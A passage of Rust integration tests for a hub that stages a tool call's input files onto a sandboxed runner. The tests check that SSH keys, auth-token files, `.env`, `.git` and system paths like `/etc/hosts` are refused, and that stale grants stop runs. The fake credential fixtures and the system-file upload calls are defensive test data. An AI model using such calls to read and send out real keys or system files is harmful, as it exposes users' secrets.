        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let why = w.refused(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "output_file": "out.bin" })).await;
    assert!(why.contains("bounds how long Pill keeps its data"), "{why}");
    studio_never_asked(&mut w).await;
}

/// The studio is sent no order.
async fn studio_never_asked(w: &mut World) {
    assert!(tokio::time::timeout(Duration::from_millis(300), w.studio.until("an order it was never sent", order_of)).await.is_err(), "the studio runs nothing");
}

fn inputs_features() -> [&'static str; 6] {
    use pill_proto::integrations_exec::INTEGRATION_EXEC_INPUT_FILES_FEATURE;
    [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUN_FOLDER_FEATURE, INTEGRATION_EXEC_INPUT_FILES_FEATURE]
}

/// The laptop gives what a call's `input_files` name out of `own`, until the
/// call is answered: its result, and how much was asked of the laptop.
/// `unsized_listing`: its listings say every file is empty.
async fn laptop_gives(laptop: &mut StandIn, thread: &ThreadId, own: &Path, call: &str, unsized_listing: bool) -> (ToolResult, usize) {
    let mut asked = 0;
    loop {
        // Nothing more after some were given: the run was sent, not refused.
        let waited = format!("a file asked for ({asked} given), or {call}'s result");
        let (done, answer) = tokio::time::timeout(QUICK, laptop.until(&waited, |frame| match result_of(frame, call) {
            Some(result) => Some((Some(result), None)),
            None => common::reads_inputs(Some(own), thread, frame).map(|answer| (None, Some(answer))),
        }))
        .await
        .expect("in time");
        if let Some(result) = done {
            return (result, asked);
        }
        asked += 1;
        let mut answer = answer.unwrap();
        if let (true, NodeFrame::FolderPage(page)) = (unsized_listing, &mut answer) {
            page.entries.iter_mut().for_each(|entry| entry.size = 0);
        }
        laptop.send(&answer).await;
    }
}

/// The studio takes a run's files, and runs it or lets go of them: what it
/// was given, and the run, where one came.
async fn studio_takes(studio: &mut StandIn) -> (common::InputsTaken, Option<IntegrationOp>) {
    let mut taken = common::InputsTaken::default();
    loop {
        let order = tokio::time::timeout(QUICK, studio.until("a run's files, or the run", order_of)).await.expect("the studio is asked");
        let staged = taken.take(&order.op);
        let ran = staged.is_none();
        let result = staged.unwrap_or_else(|| IntegrationResult::Ran(IntegrationRunOutput { exit_code: Some(0), stdout: "deployed\n".into(), duration_ms: 3, ..IntegrationRunOutput::default() }));
        studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
        if ran || taken.released {
            return (taken, ran.then_some(order.op));
        }
    }
}

/// `integration_exec`'s `input_files` (`itm_01MAV1TTW6DE80AX90GWEYV67J`): a
/// folder with its dot folders, one remapped, a file and an empty one, read
/// out of the thread's own folder and given to the run on the studio in its
/// order, byte for byte, and counted in the answer. A run given none is
/// sent as before and says nothing of them.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_runs_input_files_reach_the_machine_that_runs_it() {
    let mut w = World::open("integrations-input-files", &inputs_features(), Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let own = Scratch::new("integrations-input-files-own");
    let raw: Vec<u8> = (0..=255u8).cycle().take(3_000).collect();
    common::made_under(&own.dir, &[(".cloudflare/output/v1/config.json", b"{}"), (".cloudflare/output/v1/static/index.html", "h\u{e9}".as_bytes()), (".cloudflare/output/empty", b""), ("apps/site/dist/build/app.bin", &raw), ("notes.txt", b"n")]);
    let inputs = json!([".cloudflare/output", { "from": "apps/site/dist", "to": "." }, { "from": "./notes.txt", "to": "docs/notes.md" }]);
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["release", "upload", "v1", "docs/notes.md"], "input_files": inputs })).await;
    let ((result, _), (taken, op)) = tokio::join!(laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false), studio_takes(&mut w.studio));
    assert_eq!(result.error, None, "{result:?}");
    let want: Vec<(&str, &[u8])> = vec![(".cloudflare/output/empty", b""), (".cloudflare/output/v1/config.json", b"{}"), (".cloudflare/output/v1/static/index.html", "h\u{e9}".as_bytes()), ("build/app.bin", &raw), ("docs/notes.md", b"n")];
    assert_eq!(taken.files.iter().map(|(path, bytes)| (path.as_str(), bytes.as_slice())).collect::<Vec<_>>(), want);
    assert_eq!(taken.pieces, 0, "small: in the order itself");
    assert!(matches!(op, Some(IntegrationOp::Exec { run, .. }) if run.proxied && !run.disallow_input_files));
    let answer: Value = serde_json::from_str(&result.content).unwrap();
    assert_eq!((answer["staged_files"].as_u64(), answer["staged_bytes"].as_u64(), answer["stdout"].as_str()), (Some(5), Some(2 + 3 + 3_000 + 1), Some("deployed\n")), "{answer}");

    for none in [json!([]), Value::Null] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "input_files": none })).await;
        let ((result, asked), (taken, _)) = tokio::join!(laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false), studio_takes(&mut w.studio));
        let answer: Value = serde_json::from_str(&result.content).unwrap();
        assert!(asked == 0 && taken.files.is_empty() && answer.get("staged_files").is_none() && answer.get("staged_bytes").is_none(), "{answer}");
    }
    let _ = (&w.hub, &w.laptop_id);
}

/// A call of the laptop's own on what the laptop keeps, until it is answered:
/// its result, how many files were asked for, and the run, where one came.
async fn laptop_runs_its_own(w: &mut World, own: &Path, args: Value) -> (ToolResult, usize, Option<IntegrationOp>) {
    let call = w.call(EXEC_TOOL, args).await;
    let (thread, mut taken, mut asked, mut ran) = (w.thread.clone(), common::InputsTaken::default(), 0, None);
    loop {
        let waited = format!("a file asked for ({asked} given), the run, or {call}'s result");
        let (done, order, answer) = tokio::time::timeout(QUICK, w.laptop.until(&waited, |frame| match (result_of(frame, &call), order_of(frame)) {
            (None, None) => common::reads_inputs(Some(own), &thread, frame).map(|answer| (None, None, Some(answer))),
            (done, order) => Some((done, order, None)),
        }))
        .await
        .expect("in time");
        if let Some(result) = done {
            return (result, asked, ran);
        }
        if let Some(answer) = answer {
            asked += 1;
            w.laptop.send(&answer).await;
        }
        if let Some(order) = order {
            let result = taken.take(&order.op).unwrap_or_else(|| {
                ran = Some(order.op.clone());
                IntegrationResult::Ran(IntegrationRunOutput { exit_code: Some(0), stdout: "done\n".into(), duration_ms: 3, ..IntegrationRunOutput::default() })
            });
            w.laptop.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
        }
    }
}

/// `#80541` P1-1: a call given `input_files` is held in the OS's sandbox on
/// its own machine too, its words with it, and nothing else about it is a
/// call from elsewhere's: it runs with other machines turned off, and at its
/// grant past the level those are held to. Given none, it runs as before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machines_own_run_is_held_when_it_is_given_files() {
    let mut w = World::open_with("integrations-input-files-local", &inputs_features(), Runs::LaptopHosts, |hub, root, _| {
        let at = root.join("integrations/github/pill-plugin.json");
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(&at).unwrap()).unwrap();
        manifest["runtime"]["proxy_max_tier"] = json!("read_only");
        std::fs::write(&at, manifest.to_string()).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let laptop = w.laptop_id.clone();
    let connection = w.client.created("integration.connect", json!({ "integration_id": "github", "default_node": laptop }));
    let profile = w.client.created("integration.profile_add", json!({ "integration_id": "github", "name": "Work", "slug": "work", "account_label": "octo", "capability_tier": "admin" }));
    w.hub.signed_in(&profile);
    w.grant("github", "standard");
    let own = Scratch::new("integrations-input-files-local-own");
    common::made_under(&own.dir, &[("dist/app.js", b"x")]);
    let upload = |last: &str, given: bool| {
        let mut args = json!({ "integration": "github", "args": ["release", "upload", "v1", last] });
        if given {
            args["input_files"] = json!(["dist"]);
        }
        args
    };
    for reached in [true, false] {
        w.client.done("integration.update", json!({ "connection": connection, "proxy_allowed": reached }));
        let (result, asked, op) = laptop_runs_its_own(&mut w, &own.dir, upload("dist/app.js", true)).await;
        assert_eq!(result.error, None, "{result:?}");
        let Some(IntegrationOp::Exec { run, input_files, .. }) = op else { panic!("{op:?}") };
        assert!(run.proxied && !run.disallow_input_files && !run.allowed_hosts.is_empty(), "held, and its own hosts reached: {run:?}");
        assert_eq!(run.run_folder, None, "it starts where its files are put");
        assert!(asked > 0 && input_files.iter().map(|file| file.path.as_str()).eq(["dist/app.js"]), "{input_files:?}");

        // A path of the machine's: refused with no file read, saying why here.
        let (result, asked, op) = laptop_runs_its_own(&mut w, &own.dir, upload("/etc/hosts", true)).await;
        let why = result.error.unwrap_or_default();
        assert!(asked == 0 && op.is_none() && why.contains("`/etc/hosts` names a path outside this run's own folder") && why.contains("A call given `input_files` is held"), "{why}");

        // Nor does one start in another folder than its files': none is read.
        let mut both = upload("dist/app.js", true);
        both["folder"] = json!("dist");
        let (result, asked, op) = laptop_runs_its_own(&mut w, &own.dir, both).await;
        let why = result.error.unwrap_or_default();
        assert!(asked == 0 && op.is_none() && why.contains("`folder` or `input_files`, never both"), "{why}");

        let (result, _, op) = laptop_runs_its_own(&mut w, &own.dir, upload("/etc/hosts", false)).await;
        assert_eq!(result.error, None, "{result:?}");
        assert!(matches!(&op, Some(IntegrationOp::Exec { run, .. }) if !run.proxied && run.argv.last().is_some_and(|word| word == "/etc/hosts")), "given none, as before: {op:?}");
    }
    studio_never_asked(&mut w).await;
    let _ = (&w.hub, &w.studio_id);
}

/// `itm_01MA5SQGX3CNSSV42TQMD6WCFC`: a run on the thread's own machine of an
/// integration whose manifest names `runtime.working_folder_envs` carries the
/// thread's folder (its own in Pill's state for one given none); one given
/// `input_files`, held to the folder they are put in, and one from another
/// machine carry the variables alone. One that names none carries neither.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_threads_folder_goes_only_with_its_machines_own_unheld_run() {
    let names_roots = |hub: &mut HubProcess, root: &Path, _: &str| {
        let at = root.join("integrations/github/pill-plugin.json");
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(&at).unwrap()).unwrap();
        manifest["runtime"]["working_folder_envs"] = json!(["EXAMPLE_ROOTS"]);
        std::fs::write(&at, manifest.to_string()).unwrap();
        hub.stop();
        hub.start_again();
    };
    let list = |given: bool| match given {
        true => json!({ "integration": "github", "args": ["pr", "list"], "input_files": ["dist"] }),
        false => json!({ "integration": "github", "args": ["pr", "list"] }),
    };
    let own = Scratch::new("integrations-working-folders-own");
    common::made_under(&own.dir, &[("dist/app.js", b"x")]);

    let mut w = World::open_with("integrations-working-folders", &inputs_features(), Runs::LaptopHosts, names_roots).await;
    let laptop = w.laptop_id.clone();
    w.connect("github", &laptop, Some(("Work", "work")), "standard").unwrap();
    w.connect("aws", &laptop, Some(("Work", "work")), "standard").unwrap();
    let threads_own = format!("~/.pill/node/threads/{}", w.thread);
    for (given, folders) in [(false, vec![threads_own]), (true, Vec::new())] {
        let (result, _, op) = laptop_runs_its_own(&mut w, &own.dir, list(given)).await;
        assert_eq!(result.error, None, "{result:?}");
        let Some(IntegrationOp::Exec { run, .. }) = op else { panic!("{op:?}") };
        assert_eq!((run.proxied, run.working_folder_envs, run.working_folders), (given, words(&["EXAMPLE_ROOTS"]), folders), "given files: {given}");
    }
    let (result, _, op) = laptop_runs_its_own(&mut w, &own.dir, json!({ "integration": "aws", "args": ["s3", "ls"] })).await;
    assert_eq!(result.error, None, "{result:?}");
    assert!(matches!(&op, Some(IntegrationOp::Exec { run, .. }) if run.working_folder_envs.is_empty() && run.working_folders.is_empty()), "{op:?}");
    drop(w);

    let mut w = World::open_with("integrations-working-folders-elsewhere", &inputs_features(), Runs::Laptop, names_roots).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let call = w.call(EXEC_TOOL, list(false)).await;
    let order = w.studio_runs_for(&call, "").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.proxied && run.working_folder_envs == words(&["EXAMPLE_ROOTS"]) && run.working_folders.is_empty()), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);
}

/// A machine that can hold no run in its OS's sandbox is given no files by
/// its own threads either, and none is read; without them it runs.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_that_cannot_hold_a_run_is_given_no_files() {
    use pill_proto::integrations_exec::INTEGRATION_EXEC_INPUT_FILES_FEATURE;
    let mut w = World::open("integrations-input-files-unheld", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_EXEC_INPUT_FILES_FEATURE], Runs::LaptopHosts).await;
    let laptop = w.laptop_id.clone();
    w.connect("github", &laptop, Some(("Work", "work")), "standard").unwrap();
    let own = Scratch::new("integrations-input-files-unheld-own");
    common::made_under(&own.dir, &[("dist/app.js", b"x")]);
    let (result, asked, op) = laptop_runs_its_own(&mut w, &own.dir, json!({ "integration": "github", "args": ["pr", "list"], "input_files": ["dist"] })).await;
    let why = result.error.unwrap_or_default();
    assert!(asked == 0 && op.is_none() && why.contains("in its own sandbox") && why.contains("A call given `input_files` is held"), "{why}");
    let (result, _, op) = laptop_runs_its_own(&mut w, &own.dir, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    assert!(result.error.is_none() && matches!(&op, Some(IntegrationOp::Exec { run, .. }) if !run.proxied), "{result:?}: {op:?}");
    let _ = (&w.hub, &w.studio_id);
}

/// More than an order carries is staged on the studio first, 1 MiB at a
/// time, each file held to its SHA-256, then named by its token alone:
/// known from the listing, or only found out as the files are read. The
/// token is never said.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn large_input_files_are_staged_a_piece_at_a_time_before_the_run() {
    let mut w = World::open("integrations-input-files-large", &inputs_features(), Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let own = Scratch::new("integrations-input-files-large-own");
    let bytes = |len: u32, by: u32| (0..len).map(|n| (n.wrapping_mul(by) >> 13) as u8).collect::<Vec<u8>>();
    let (a, b) = (bytes(3 << 20, 2_654_435_761), bytes((5 << 20) / 2 + 77, 2_246_822_519));
    common::made_under(&own.dir, &[("dist/a.bin", &a), ("dist/b.bin", &b), ("dist/c/empty", b""), ("dist/z.txt", b"z")]);
    for unsized_listing in [false, true] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["release", "upload", "v1"], "input_files": ["dist"] })).await;
        let ((result, _), (taken, op)) = tokio::join!(laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, unsized_listing), studio_takes(&mut w.studio));
        assert_eq!(result.error, None, "{result:?}");
        assert!(taken.pieces >= 8 && !taken.released, "{} pieces", taken.pieces);
        assert_eq!(taken.files.keys().collect::<Vec<_>>(), ["dist/a.bin", "dist/b.bin", "dist/c/empty", "dist/z.txt"]);
        assert!(taken.files["dist/a.bin"] == a && taken.files["dist/b.bin"] == b && taken.files["dist/c/empty"].is_empty() && taken.files["dist/z.txt"] == b"z", "every byte");
        assert!(matches!(op, Some(IntegrationOp::Exec { input_files, input_spool: Some(_), .. }) if input_files.is_empty()));
        let answer: Value = serde_json::from_str(&result.content).unwrap();
        assert_eq!((answer["staged_files"].as_u64(), answer["staged_bytes"].as_u64()), (Some(4), Some((a.len() + b.len() + 1) as u64)), "{answer}");
        studio_never_asked(&mut w).await;
    }
    for said in [serde_json::to_string(&w.client.events()).unwrap(), w.hub.log_text()] {
        assert!(!said.contains(common::INPUTS_TOKEN), "its token is never said");
    }
    let _ = (&w.hub, &w.laptop_id);
}

/// What `input_files` may not name is refused with the studio never asked;
/// what is wrong with how they are named, at read-only, or where the studio
/// runs a pill.dev from before them, before the laptop is asked for a thing.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn input_files_that_may_not_be_given_run_nothing() {
    let mut w = World::open("integrations-input-files-refused", &inputs_features(), Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let own = Scratch::new("integrations-input-files-refused-own");
    common::made_under(&own.dir, &[("dist/a", b"a"), ("other/A", b"A"), ("linked/a", b"a"), (".ssh/id_ed25519", b"key"), ("one.txt", b"1")]);
    common::made_under(&own.dir, &[("app/a", b"a"), ("app/inner/.npmrc", b"//r/:_authToken=t"), ("app/inner/b", b"b"), ("repo/.git/config", b"[core]"), ("env/.env.local", b"A=1"), ("conf/src/Tool.Config.ts", b"x"), ("root/package.json", b"{}")]);
    #[cfg(unix)]
    std::os::unix::fs::symlink(own.dir.join("one.txt"), own.dir.join("linked/link")).unwrap();
    std::fs::create_dir_all(own.dir.join("empty/inner")).unwrap();
    for n in 0..=512 {
        common::made_under(&own.dir, &[(&format!("many/{n}"), b"")]);
    }
    common::made_under(&own.dir, &[(&format!("deep/{}/f", ["d"; 17].join("/")), b"")]);
    std::fs::create_dir_all(own.dir.join("huge")).unwrap();
    std::fs::File::create(own.dir.join("huge/sparse")).unwrap().set_len((64 << 20) + 1).unwrap();
    let outside = Scratch::new("integrations-input-files-outside");
    common::made_under(&outside.dir, &[("x", b"x")]);
    let outside = outside.dir.to_str().unwrap().to_owned();
    for (inputs, why) in [
        #[cfg(unix)]
        (json!(["linked"]), "holds a link, linked/link"),
        (json!(["empty"]), "holds no files"),
        (json!(["many"]), "at most 512 files"),
        (json!(["deep"]), "deep"),
        (json!(["huge"]), "more than 64 MiB"),
        (json!(["missing"]), "could not be read"),
        (json!([{ "from": outside, "to": "x" }]), "is not inside a place this request may read"),
        (json!([{ "from": "one.txt", "to": "." }]), "is a file"),
        (json!(["one.txt/"]), "is a file"),
        (json!(["dist", { "from": "other", "to": "dist" }]), "would land"),
        // A login in a folder: refused whole, naming the folder as the call
        // does and never what is in it.
        (json!(["app"]), "app/inner holds a key, a login"),
        (json!([{ "from": "app", "to": "." }]), "app/inner holds a key, a login"),
        (json!(["app/inner"]), "app/inner holds a key, a login"),
        // What no run is given, and what this one's manifest blocks, found in
        // a folder or by where it would go.
        (json!(["repo"]), "\"repo/.git\" is never put in a run's folder"),
        (json!(["env"]), "\"env/.env.local\" is never put in a run's folder"),
        (json!(["conf"]), "\"conf/src/Tool.Config.ts\" is blocked for this integration"),
        (json!([{ "from": "root", "to": "." }]), "\"package.json\" is blocked for this integration"),
    ] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "input_files": inputs })).await;
        let (result, asked) = laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false).await;
        let said = result.error.unwrap_or_else(|| panic!("not refused: {inputs}"));
        assert!(said.contains(why) && asked > 0, "{inputs}: {said}");
        assert!(!why.contains("a login") || !said.contains("npmrc"), "never which: {said}");
    }
    let unasked = async |w: &mut World, inputs: Value| {
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "input_files": inputs })).await;
        let (result, asked) = laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false).await;
        assert_eq!(asked, 0, "the laptop is asked for nothing: {inputs}");
        result.error.unwrap_or_else(|| panic!("not refused: {inputs}"))
    };
    assert!(unasked(&mut w, json!(["../x"])).await.contains("`input_files`"));
    // Keys and logins, by their name alone.
    for keys in [json!([".ssh"]), json!([{ "from": ".ssh/id_ed25519", "to": "x" }])] {
        assert!(unasked(&mut w, keys).await.contains("is never read"));
    }
    assert!(unasked(&mut w, json!("dist")).await.contains("is a list"));
    // Named to go where none may, before one is read.
    for (named, why) in [(json!(["repo/.git"]), "never put"), (json!([".env"]), "never put"), (json!([{ "from": "one.txt", "to": "x/BUNFIG.toml" }]), "never put"), (json!(["tool.config.ts"]), "blocked for this integration"), (json!([{ "from": "one.txt", "to": "package.json" }]), "blocked for this integration")] {
        let said = unasked(&mut w, named).await;
        assert!(said.contains(why), "{said}");
    }
    studio_never_asked(&mut w).await;

    // Read-only, by the grant and by the profile alone.
    w.grant("github", "read_only");
    assert!(unasked(&mut w, json!(["dist"])).await.contains("takes no `input_files` at read-only"));
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"] })).await;
    let order = w.studio_runs_for(&call, "").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.disallow_input_files), "the node is told to refuse any: {:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);
    w.grant("github", "standard");
    let viewer = w.client.created("integration.profile_add", json!({ "integration_id": "github", "name": "Viewer", "slug": "viewer", "account_label": "octo", "capability_tier": "read_only" }));
    w.hub.signed_in(&viewer);
    w.grant("github", "standard");
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "profile": "viewer", "args": ["pr", "list"], "input_files": ["dist"] })).await;
    let (result, asked) = laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false).await;
    assert!(asked == 0 && result.error.as_deref().is_some_and(|why| why.contains("takes no `input_files` at read-only")), "{result:?}");
    studio_never_asked(&mut w).await;
    let _ = (&w.hub, &w.laptop_id);
}

/// A manifest that does not say its runs may be given files
/// (`runtime.allow_input_files`) refuses any before one is read, and its
/// machine is told to refuse them again; Cloudflare's own takes a build and
/// blocks the project files `cf` would run as code.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn input_files_are_for_integrations_whose_manifest_takes_them() {
    let mut w = World::open_with("integrations-input-files-opt-in", &inputs_features(), Runs::Laptop, |hub, root, _| {
        let to = root.join("integrations/cloudflare");
        std::fs::create_dir_all(&to).unwrap();
        std::fs::copy(plugins().join("integrations/cloudflare/pill-plugin.json"), to.join("pill-plugin.json")).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    let own = Scratch::new("integrations-input-files-opt-in-own");
    common::made_under(&own.dir, &[
        (".cloudflare/output/v1/config.json", b"{}"),
        (".cloudflare/output/v1/workers/default/bundle/package.json", b"{}"),
        ("site/index.html", b"hi"),
        ("wrangler.jsonc", b"{}"),
        ("app/src/cloudflare.config.ts", b"x"),
        ("root/package.json", b"{}"),
    ]);

    w.connect("aws", &studio, Some(("Work", "work")), "standard").unwrap();
    let call = w.call(EXEC_TOOL, json!({ "integration": "aws", "args": ["s3", "ls"], "input_files": ["site"] })).await;
    let (result, asked) = laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false).await;
    assert!(asked == 0 && result.error.as_deref().is_some_and(|why| why.contains("runtime.allow_input_files")), "{result:?}");
    let call = w.call(EXEC_TOOL, json!({ "integration": "aws", "args": ["s3", "ls"] })).await;
    let order = w.studio_runs_for(&call, "").await;
    assert!(matches!(&order.op, IntegrationOp::Exec { run, .. } if run.disallow_input_files), "{:?}", order.op);
    assert_eq!(w.result(&call).await.error, None);

    w.connect("cloudflare", &studio, Some(("Work", "work")), "standard").unwrap();
    let call = w.call(EXEC_TOOL, json!({ "integration": "cloudflare", "args": ["zones", "list"], "input_files": [".cloudflare/output", "site", "wrangler.jsonc"] })).await;
    let ((result, _), (taken, op)) = tokio::join!(laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false), studio_takes(&mut w.studio));
    assert_eq!(result.error, None, "{result:?}");
    assert_eq!(taken.files.keys().collect::<Vec<_>>(), [".cloudflare/output/v1/config.json", ".cloudflare/output/v1/workers/default/bundle/package.json", "site/index.html", "wrangler.jsonc"]);
    let Some(IntegrationOp::Exec { run, .. }) = op else { panic!("{op:?}") };
    assert!(!run.disallow_input_files && run.blocked_input_files.iter().any(|entry| entry == "cloudflare.config.ts"), "its machine holds them again: {:?}", run.blocked_input_files);
    for (inputs, read) in [
        (json!(["cloudflare.config.ts", "site"]), false),
        (json!([{ "from": "site/index.html", "to": "a/cloudflare.config.mjs" }]), false),
        (json!([{ "from": "site/index.html", "to": "package.json" }]), false),
        (json!(["app"]), true),
        (json!([{ "from": "root", "to": "." }]), true),
    ] {
        let call = w.call(EXEC_TOOL, json!({ "integration": "cloudflare", "args": ["zones", "list"], "input_files": inputs })).await;
        let (result, asked) = laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false).await;
        assert!((asked > 0) == read && result.error.as_deref().is_some_and(|why| why.contains("is blocked for this integration")), "{inputs}: {result:?}");
    }
    studio_never_asked(&mut w).await;
    let _ = (&w.hub, &w.laptop_id);
}

/// The machine a run goes to given to another, or its access taken away,
/// while the run's files are read: the run is not sent to it. A profile moved
/// is signed in to again where it went, so only its machine has changed; the
/// one it left is sent the wipe of what it kept there, and nothing else.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_changed_while_input_files_are_read_runs_nothing() {
    for (revoked, why) in [(false, "changed while `input_files` were read"), (true, "is no longer paired")] {
        let mut w = World::open(if revoked { "integrations-input-files-revoked" } else { "integrations-input-files-moved" }, &inputs_features(), Runs::Laptop).await;
        let studio = w.studio_id.clone();
        let profile = w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
        let own = Scratch::new("integrations-input-files-moved-own");
        common::made_under(&own.dir, &[("dist/a", b"a")]);
        let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "input_files": ["dist"] })).await;
        let first = tokio::time::timeout(QUICK, w.laptop.until("the first file asked for", |frame| common::reads_inputs(Some(&own.dir), &w.thread, frame))).await.expect("in time");
        if revoked {
            w.client.done("node.revoke", json!({ "node": studio }));
        } else {
            let laptop = w.laptop_id.clone();
            w.client.done("integration.profile_update", json!({ "profile": profile, "node": laptop }));
            w.hub.signed_in(&profile);
        }
        w.laptop.send(&first).await;
        let (result, _) = laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false).await;
        assert!(result.error.as_deref().is_some_and(|said| said.contains(why)), "{why}: {result:?}");
        if !revoked {
            let wipe = w.studio_answers(IntegrationResult::ProfileWiped { removed_secrets: true, removed_profile_dir: true, left: None }).await;
            assert_eq!(wipe.op, IntegrationOp::ProfileWipe { integration_id: "github".into(), profile: "work".into() });
            studio_never_asked(&mut w).await;
        }
        let _ = &w.hub;
    }
}

/// A run given files and writing an `output_file`: where that lands is
/// looked at, and its lease minted, only once the files are ready, so the
/// time they took is none of the lease's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_output_file_is_leased_once_the_input_files_are_ready() {
    let features: Vec<&str> = inputs_features().into_iter().chain([pill_proto::integrations_exec::INTEGRATION_EXEC_OUTPUT_FILE_FEATURE]).collect();
    let mut w = World::open("integrations-input-files-lease", &features, Runs::LaptopSaves).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let own = Scratch::new("integrations-input-files-lease-own");
    common::made_under(&own.dir, &[("dist/a", b"a"), ("dist/b", b"b")]);
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["pr", "list"], "input_files": ["dist"], "output_file": "out.json" })).await;
    let mut read = 0;
    let stat = loop {
        let (stat, answer) = tokio::time::timeout(QUICK, w.laptop.until("a file asked for, or where the output lands", |frame| match frame {
            HubFrame::FileStat(order) => Some((Some(order.clone()), None)),
            frame => common::reads_inputs(Some(&own.dir), &w.thread, frame).map(|answer| (None, Some(answer))),
        }))
        .await
        .expect("in time");
        match (stat, answer) {
            (Some(stat), _) => break stat,
            (_, Some(answer)) => {
                read += 1;
                w.laptop.send(&answer).await;
            }
            _ => unreachable!(),
        }
    };
    assert_eq!(read, 3, "the folder and both its files first");
    // Not the thread's to write: refused, nothing run.
    let reply = pill_proto::node_files::FileStatReply { path: "/work/out.json".into(), version: pill_proto::node_files::FileVersion::absent(), writable: false, media_type: None, lease_epoch: None };
    w.laptop.send(&NodeFrame::FileStatResult(pill_proto::wire::FileStatResult { id: stat.id, reply: Some(reply), error: None })).await;
    let result = w.result(&call).await;
    assert!(result.error.as_deref().is_some_and(|why| why.contains("is not this thread's to write")), "{result:?}");
    studio_never_asked(&mut w).await;
    let _ = (&w.hub, &w.laptop_id);
}

/// The thread's access lowered while its files are read: the run planned on
/// the access it had is not sent, and what was staged for it is let go of.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn access_lowered_while_input_files_are_read_runs_nothing() {
    let mut w = World::open("integrations-input-files-lowered", &inputs_features(), Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let own = Scratch::new("integrations-input-files-lowered-own");
    common::made_under(&own.dir, &[("dist/a.bin", &vec![1u8; (4 << 20) + 5])]);
    let call = w.call(EXEC_TOOL, json!({ "integration": "github", "args": ["release", "upload", "v1"], "input_files": ["dist"] })).await;
    // Lowered once the hub asks for the first of them, so the run is planned
    // on what it had, and before the laptop answers.
    let first = tokio::time::timeout(QUICK, w.laptop.until("the first file asked for", |frame| common::reads_inputs(Some(&own.dir), &w.thread, frame))).await.expect("in time");
    w.grant("github", "read_only");
    w.laptop.send(&first).await;
    let ((result, _), (taken, ran)) = tokio::join!(laptop_gives(&mut w.laptop, &w.thread, &own.dir, &call, false), studio_takes(&mut w.studio));
    assert!(result.error.as_deref().is_some_and(|why| why.contains("changed while `input_files` were read")), "{result:?}");
    assert!(ran.is_none() && taken.released, "never run, and let go of");
    let _ = (&w.hub, &w.laptop_id);
}

/// A studio that says nothing of `input_files` is told to update before one
/// file is read, and runs a call without them as before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_from_before_input_files_is_sent_none() {
    let older = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let mut w = World::open("integrations-input-files-older", &older, Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.connect("github", &studio, Some(("Work", "work")), "standard").unwrap();
    let own = Scratch::new("integrations-input-files-older-own");
    common::made_under(&own.dir, &[("dist/a", b"a")]);
